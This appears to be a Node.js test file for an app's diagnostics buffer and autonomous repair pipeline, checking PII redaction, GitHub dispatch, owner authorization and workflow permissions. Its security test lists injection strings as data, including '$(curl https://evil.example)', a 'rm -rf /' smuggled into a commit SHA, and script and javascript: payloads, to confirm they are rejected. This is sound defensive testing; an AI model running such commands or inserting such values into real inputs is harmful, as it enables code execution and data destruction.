"use strict";

const test = require("node:test");
const assert = require("node:assert/strict");
const fs = require("node:fs");
const os = require("node:os");
const path = require("node:path");
const { spawn } = require("node:child_process");

const D = require("../public/diagnostics");
const { createDiagnosticsStore } = require("../diagnostics-store");
const { createOwnerAutomationStore } = require("../owner-automation-store");
const { createRepairPipeline, authorizationLevelFor } = require("../repair-manager");

test("Black Box rolling 5-minute buffer retains recent events, trims >5m, and redacts PII", () => {
  const now = 1_750_000_000_000;
  let buf = [];
  buf = D.recordBlackBoxEvent(buf, { id: "old1", at: now - 6 * 60 * 1000, code: "timer.stalled", env: "testflight" }, now);
  buf = D.recordBlackBoxEvent(buf, {
    id: "cur1",
    at: now - 30 * 1000,
    code: "coach.no_response",
    env: "testflight",
    detail: "User alice@example.com said \"bench 225\" token=sk-abc1234567890",
  }, now);
  buf = D.recordBlackBoxEvent(buf, { id: "cur2", at: now - 5 * 1000, code: "recovery.succeeded", env: "testflight", recovered: true }, now);

  const snap = D.snapshotBlackBox(buf, now);
  assert.equal(snap.windowMs, 5 * 60 * 1000);
  assert.equal(snap.count, 2);
  assert.equal(snap.failureCount, 1);
  assert.equal(snap.recoveryCount, 1);
  assert.ok(!snap.events.some(e => e.id === "old1"), "Events older than 5 minutes must roll off");
  assert.ok(!snap.lastFailure.detail.includes("alice@example.com"));
  assert.ok(!snap.lastFailure.detail.includes("bench 225"));
  assert.ok(!snap.lastFailure.detail.includes("sk-abc1234567890"));
});

test("Autonomous Repair E2E: detection -> Level 1 recovery -> issue -> dispatch -> PR -> CI -> deploy -> recurrence reopen", async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "rw-repair-e2e-"));
  let clock = 1_750_000_000_000;
  const now = () => clock;

  const diag = createDiagnosticsStore(dir, { ownerKey: "secret-owner", now });
  const automation = createOwnerAutomationStore(dir, { now });

  const ghCalls = { issues: [], dispatches: [] };
  const mockGithub = {
    configured: true,
    repo: "robertrichards45/repwright",
    async createIssue({ title, body, labels }) {
      const n = 1000 + ghCalls.issues.length + 1;
      ghCalls.issues.push({ number: n, title, body, labels });
      return { ok: true, issueNumber: n, issueUrl: `https://github.com/robertrichards45/repwright/issues/${n}` };
    },
    async dispatchWorkflow({ workflow, ref, inputs }) {
      ghCalls.dispatches.push({ workflow, ref, inputs });
      return { ok: true, workflow, ref, runId: `run-${ghCalls.dispatches.length}` };
    },
  };

  const pipeline = createRepairPipeline(dir, { now, github: mockGithub, ownerAutomation: automation });

  // 1. Bounded Level-1 recovery verification (never infinite loop)
  const recHistory = [];
  assert.equal(D.mayRecover("save.retry-once", recHistory, { now: clock }).ok, true);
  recHistory.push({ at: clock, ok: true });
  assert.equal(D.mayRecover("save.retry-once", recHistory, { now: clock }).ok, false);

  // 2. Inject synthetic timer.stalled events (confirmed + recovered)
  const sub = await diag.submit({
    events: [
      { id: "ts1", at: clock - 4000, code: "timer.stalled", env: "testflight", class: "confirmed", stage: "speaking", op: "rest-timer" },
      { id: "ts2", at: clock - 2000, code: "timer.stalled", env: "testflight", class: "recovered", recovered: true, stage: "speaking", op: "rest-timer" },
    ],
  });
  assert.equal(sub.ok, true);
  assert.equal(sub.acked.length, 2);

  // 3. Reconcile & dispatch Level-2 repair
  const r1 = await pipeline.reconcileAndDispatch(diag.rawEvents(), { statuses: diag.rawStatuses() });
  assert.equal(r1.mode, "active");
  assert.equal(r1.dispatchConfigured, true);
  assert.equal(r1.dispatchedCount, 1);
  assert.equal(ghCalls.issues.length, 1);
  assert.equal(ghCalls.dispatches.length, 1);
  assert.equal(ghCalls.dispatches[0].workflow, "autonomous-repair-live.yml");

  const jobId = r1.summary.jobs[0].id;
  assert.equal(r1.summary.jobs[0].state, "repair_dispatched");
  assert.equal(r1.summary.jobs[0].issueNumber, 1001);

  // Duplicate reconcile must NOT open another issue or dispatch again
  const rDup = await pipeline.reconcileAndDispatch(diag.rawEvents(), { statuses: diag.rawStatuses() });
  assert.equal(rDup.dispatchedCount, 0);
  assert.equal(ghCalls.issues.length, 1);

  // 4. Corrective PR -> Regression testing -> Authorized integration & deployment verification
  const prUpd = pipeline.recordVerification(jobId, {
    prNumber: 2042,
    prUrl: "https://github.com/robertrichards45/repwright/pull/2042",
    branch: "repair/timer-stalled",
    regressionTest: "test/blackbox-autonomous-repair-e2e.test.cjs",
    ciStatus: "passed",
    deploymentStatus: "verified",
    costUsd: 0.14,
    commitSha: "cafebabe",
  });
  assert.equal(prUpd.ok, true);
  assert.equal(prUpd.job.state, "monitoring");
  assert.equal(prUpd.job.prNumber, 2042);
  assert.equal(prUpd.job.ciStatus, "passed");
  assert.equal(prUpd.job.deploymentStatus, "verified");
  assert.equal(pipeline.summary().dailyCostUsd, 0.14);
  assert.ok(automation.getRegressionRegistry()[jobId], "Regression protection must be registered on verified deployment");

  // 5. Recurrence monitoring: new failure after deployment automatically reopens the job
  clock += 60_000;
  await diag.submit({
    events: [
      { id: "ts3", at: clock, code: "timer.stalled", env: "testflight", class: "confirmed", stage: "speaking", op: "rest-timer" },
    ],
  });
  const rReopen = await pipeline.reconcileAndDispatch(diag.rawEvents(), { statuses: diag.rawStatuses(), autoDispatch: false });
  assert.equal(rReopen.reopenedCount, 1);
  const reopenedJob = rReopen.summary.jobs.find(j => j.id === jobId);
  assert.equal(reopenedJob.state, "reopened");
  assert.equal(reopenedJob.returned, true);
  assert.equal(reopenedJob.priority, "critical");
  assert.equal(reopenedJob.reopenCount, 1);

  fs.rmSync(dir, { recursive: true, force: true });
});

test("Autonomous Repair Level-3 safety gate blocks high-risk features without owner approval and supports rollback", async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "rw-repair-l3-"));
  const now = () => 1_750_000_000_000;
  const automation = createOwnerAutomationStore(dir, { now });

  assert.equal(authorizationLevelFor("subscriptions", "critical"), "level3_owner_approval");
  assert.equal(authorizationLevelFor("auth", "error"), "level3_owner_approval");
  assert.equal(authorizationLevelFor("privacy", "error"), "level3_owner_approval");

  let dispatches = 0;
  const pipeline = createRepairPipeline(dir, {
    now,
    ownerAutomation: automation,
    github: {
      configured: true,
      async createIssue() { return { ok: true, issueNumber: 55 }; },
      async dispatchWorkflow() { dispatches++; return { ok: true, runId: "r55" }; },
    },
  });

  // Normal low-risk job proceeds; rollback transitions cleanly
  const res = await pipeline.reconcileAndDispatch([
    { id: "n1", env: "testflight", code: "music.interrupted", class: "confirmed", at: now() - 1000 },
    { id: "n2", env: "testflight", code: "music.interrupted", class: "confirmed", at: now() - 500 },
  ]);
  assert.equal(res.dispatchedCount, 1);
  assert.equal(dispatches, 1);
  const rb = pipeline.recordVerification(res.summary.jobs[0].id, {
    ciStatus: "failed",
    deploymentStatus: "rolled_back",
    rollbackReason: "Smoke check failed after deploy",
  });
  assert.equal(rb.job.state, "rolled_back");

  fs.rmSync(dir, { recursive: true, force: true });
});

test("Server HTTP integration: /api/diagnostics -> /api/owner/repairs/run -> /api/owner/repairs/update", async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "rw-repair-srv-"));
  const ownerKey = "test-owner-key-999";
  const port = 4391 + Math.floor(Math.random() * 500);

  const child = spawn(process.execPath, ["server.js"], {
    cwd: path.resolve(__dirname, ".."),
    env: {
      ...process.env,
      PORT: String(port),
      RW_DIAGNOSTICS_DIR: dir,
      RW_OWNER_KEY: ownerKey,
      RW_REPAIR_DISPATCH_TOKEN: "",
      GITHUB_TOKEN: "",
    },
    stdio: ["ignore", "pipe", "pipe"],
  });

  try {
    const base = `http://127.0.0.1:${port}`;
    // Wait for server health
    let ready = false;
    for (let i = 0; i < 40; i++) {
      try {
        const r = await fetch(`${base}/api/health`);
        if (r.ok) { ready = true; break; }
      } catch {}
      await new Promise(r => setTimeout(r, 100));
    }
    assert.equal(ready, true, "Server must start and respond to /api/health");

    // Unauthorized owner access must fail closed
    const unauth = await fetch(`${base}/api/owner/repairs`);
    assert.equal(unauth.status, 401);

    // Submit diagnostics events
    const ts = Date.now();
    const diagRes = await fetch(`${base}/api/diagnostics`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({
        events: [
          { id: "srv1", at: ts - 2000, code: "workout.save_failed", env: "testflight", class: "confirmed" },
        ],
      }),
    });
    assert.equal(diagRes.status, 200);

    // Run repair triage/dispatch (token unconfigured -> awaiting_dispatch_config, never fakes dispatch)
    const runRes = await fetch(`${base}/api/owner/repairs/run`, {
      method: "POST",
      headers: { "content-type": "application/json", "x-owner-key": ownerKey },
      body: "{}",
    });
    assert.equal(runRes.status, 200);
    const runJson = await runRes.json();
    assert.equal(runJson.ok, true);
    assert.equal(runJson.dispatchConfigured, false);
    assert.ok(runJson.summary.jobs.some(j => j.code === "workout.save_failed" && j.state === "awaiting_dispatch_config"));

    const getRes = await fetch(`${base}/api/owner/repairs`, {
      headers: { "x-owner-key": ownerKey },
    });
    assert.equal(getRes.status, 200);
    const getJson = await getRes.json();
    assert.ok(getJson.pipeline);
    assert.ok(getJson.pipeline.jobs.some(j => j.code === "workout.save_failed"));
  } finally {
    child.kill("SIGTERM");
    await new Promise(r => setTimeout(r, 150));
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test("Autonomous Repair Security: workflow input isolation, minimal permissions, and malicious verification input rejection", () => {
  const wfPath = path.resolve(__dirname, "..", ".github", "workflows", "autonomous-repair-live.yml");
  const yml = fs.readFileSync(wfPath, "utf8");

  // 1. Minimal permissions & checkout credential isolation. The verified live
  // workflow hands off to a separate protected PR integration workflow and
  // does not hold pull-request write authority itself.
  assert.ok(!/pull-requests:\s*write/.test(yml), "Workflow must not request pull-requests: write");
  assert.ok(/contents:\s*write/.test(yml), "Workflow must be able to push isolated repair branches");
  assert.ok(/persist-credentials:\s*true/.test(yml), "Checkout must retain scoped credentials for branch push");
  assert.ok(/integration manifest/.test(yml), "Verified repairs must hand off to the protected integration workflow");
  assert.ok(/source_run_id/.test(yml), "Integration handoff must bind to the exact verified live run");
  const integration = fs.readFileSync(path.resolve(__dirname, "..", ".github", "workflows", "autonomous-repair-integrate.yml"), "utf8");
  assert.ok(/pull-requests:\s*write/.test(integration), "Only the protected integration workflow may request pull-requests: write");
  assert.ok(/GH_REPAIR_TOKEN/.test(integration) && /branches\/main\/protection/.test(integration), "Integration must use an owner-configured protected-read token or fail closed");
  assert.ok(/SOURCE_RUN_ID/.test(integration) && /SOURCE_SHA/.test(integration) && /workflow_run/.test(integration) && /Autonomous Repair Live/.test(integration), "Integration must validate the originating live run and exact commit");
  assert.ok(/branches\/main\/protection/.test(integration) && /required_status_checks/.test(integration), "Integration must fail closed without protected main and required checks");
  assert.ok(integration.includes('test "$(git rev-parse HEAD)" = "$VERIFIED_SHA"'), "Integration must apply only the independently verified candidate commit");
  assert.ok(yml.includes("VERIFIED_SHA=$(git rev-parse HEAD)") && yml.includes("verified_sha:$verified_sha"), "Manifest must bind the actual tested repair branch tip, not just the dispatch SHA");
  assert.ok(integration.includes("source_run_id") && integration.includes('= "$SOURCE_RUN_ID"'), "Artifact must identify the originating run");
  assert.ok(integration.includes('--match-head-commit "$VERIFIED_SHA"'), "Protected merge must reject PR head drift");
  assert.ok(!/gh pr merge[^\n]*--auto/.test(integration), "Do not enable a delayed merge that could consume a different candidate");
  assert.ok(!/gh issue close/.test(integration), "Merge is not proof of production deployment");
  assert.ok(integration.indexOf("unsafe issue number") < integration.indexOf('>> "$GITHUB_ENV"'), "Validate manifest fields before exporting environment variables");
  assert.ok(!/git push[^\n]*--force/.test(integration) && !/git push origin main/.test(yml), "Repair integration must never force-push or directly update main");
  assert.ok(!/gh pr review[^\n]*--approve/.test(integration), "Integration must never self-approve a repair");

  // 2. No direct ${{ inputs.* }} interpolation inside run: or script: blocks
  const scriptBlock = yml.split("script: |")[1] || "";
  assert.ok(!/\$\{\{\s*inputs\./.test(scriptBlock), "script: block must never interpolate ${{ inputs.* }} directly");
  const runMatch = yml.match(/run:\s*\|[\s\S]*?(?=\n\s*- name:|\n$)/g) || [];
  for (const r of runMatch) {
    assert.ok(!/\$\{\{\s*inputs\./.test(r), "run: block must never interpolate ${{ inputs.* }} directly");
  }

  // 3. cleanLabel allows real fingerprints (#) and blocks injection payloads
  const cleanLabel = (value) => /^[a-zA-Z0-9_.:#|-]{1,128}$/.test(value || "") ? value : "unknown";
  assert.equal(cleanLabel("timer.stalled#1a2b3c"), "timer.stalled#1a2b3c");
  for (const bad of ["'; process.exit(1); //", "$(curl https://evil.example)", "bad\nline", "<script>alert(1)</script>", "`id`"]) {
    assert.equal(cleanLabel(bad), "unknown", `Malicious input must be neutralized: ${bad}`);
  }

  // 4. recordVerification rejects malicious PR URLs, invalid SHAs, and invalid statuses
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "rw-repair-sec-"));
  const pipeline = createRepairPipeline(dir, {
    now: () => 1_750_000_000_000,
    github: { configured: true, createIssue: async () => ({ ok: true, issueNumber: 9 }), dispatchWorkflow: async () => ({ ok: true, runId: "r9" }) },
  });
  return pipeline.reconcileAndDispatch([
    { id: "s1", env: "testflight", code: "timer.stalled", class: "confirmed", at: 1_750_000_000_000 - 1000 },
    { id: "s2", env: "testflight", code: "timer.stalled", class: "confirmed", at: 1_750_000_000_000 - 500 },
  ]).then(res => {
    const jobId = res.summary.jobs[0].id;
    assert.equal(pipeline.recordVerification(jobId, { prNumber: 1, prUrl: "javascript:alert(1)" }).status, 400);
    assert.equal(pipeline.recordVerification(jobId, { prNumber: 1, prUrl: "https://evil.example/pull/1" }).status, 400);
    assert.equal(pipeline.recordVerification(jobId, { commitSha: "not-a-sha;rm -rf /" }).status, 400);
    assert.equal(pipeline.recordVerification(jobId, { ciStatus: "bypassed" }).status, 400);
    assert.equal(pipeline.recordVerification(jobId, { deploymentStatus: "forced" }).status, 400);
    fs.rmSync(dir, { recursive: true, force: true });
  });
});
